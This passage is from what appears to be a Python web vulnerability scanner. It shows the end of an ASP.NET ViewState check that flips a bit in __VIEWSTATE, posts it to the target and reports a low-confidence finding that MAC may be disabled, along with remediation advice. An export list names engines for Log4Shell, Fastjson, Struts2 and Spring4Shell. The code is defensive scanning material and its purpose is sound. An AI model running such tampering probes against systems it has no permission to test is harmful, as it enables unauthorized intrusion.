            tampered_bytes[len(tampered_bytes) // 2] ^= 0x01
            tampered = base64.b64encode(bytes(tampered_bytes)).decode()
            tampered += "=" * (-len(tampered) % 4)

            post_data = {"__VIEWSTATE": tampered}
            gen = self.GENERATOR_RE.search(text)
            if gen:
                post_data["__VIEWSTATEGENERATOR"] = gen.group(1)

            base_data = dict(post_data)
            base_data["__VIEWSTATE"] = original
            resp_base = await async_post(
                target, data=base_data, session=session, timeout=settings.timeout, no_retry=True,
            )
            base_text = (resp_base[1] or "") if (resp_base is not None and isinstance(resp_base[1], str)) else ""
            base_status = resp_base[0] if resp_base is not None else 0

            resp2 = await async_post(target, data=post_data, session=session, timeout=settings.timeout, no_retry=True)
            if resp2 is None:
                return findings
            status, post_text = resp2[0], resp2[1] or ""  # noqa: F841 - Assignment for triggering side effects or retaining debugging clues
            if not isinstance(post_text, str):
                return findings
            post_lower = post_text.lower()

            # ⇒ Clear negative conclusion, do not report vulnerability (original implementation reported High, semantic inversion).
            for sig in self.MAC_REJECT_PATTERNS:
                if sig in post_lower:
                    self.log_debug(f"ViewState MAC 已启用（服务端拒绝篡改：{sig}）⇒ 不报")
                    return findings

            # ViewState, whether tampering is acceptable cannot be judged ⇒ Insufficient premise, do not report.
            if status == base_status and post_text == base_text:
                self.log_debug("篡改后的响应与原样基线完全一致 ⇒ 页面未消费 ViewState，前提不足，不报")
                return findings

            _reject_hint = any(k in post_lower for k in (
                "exception", "error", "invalid", "failed", "denied", "forbidden",
            ))
            if not (200 <= status < 300) or _reject_hint:
                self.log_debug(f"篡改 ViewState 后未获接受（status={status} reject_hint={_reject_hint}）⇒ 不报")
                return findings
            findings.append({
                'url': target,
                'parameter': '__VIEWSTATE',
                'payload': f'base64 翻转(长度{len(tampered_bytes)})',
                'type': 'ViewState篡改被接受(疑似未启用MAC)',
                'severity': 'Low',
                'engine_confidence': '低',
                'confidence': 'low',
                'evidence': (
                    '篡改 __VIEWSTATE 后服务端仍返回 2xx 且响应与原样基线不同、无任何 MAC/解析拒绝文案',
                    ' —— 仅说明该字段未触发校验拒绝，**不足以证明可反序列化**，需人工用 YSOSerial.Net 验证',
                ),
                'needs_manual': True,
                'recommendation': '启用 ViewState MAC(enableViewStateMac=true + machineKey),或升级 .NET 4.5.2+ 并保留兼容开关',
            })
            return findings
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.debug(f"[{self.name}] ViewState 检测异常: {e}")
        return findings

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        return None


__all__ = [
    'Log4ShellEngine',
    'FastjsonDeserializationEngine',
    'Struts2OGNLEngine',
    'Spring4ShellEngine',
    'ViewStateEngine',
]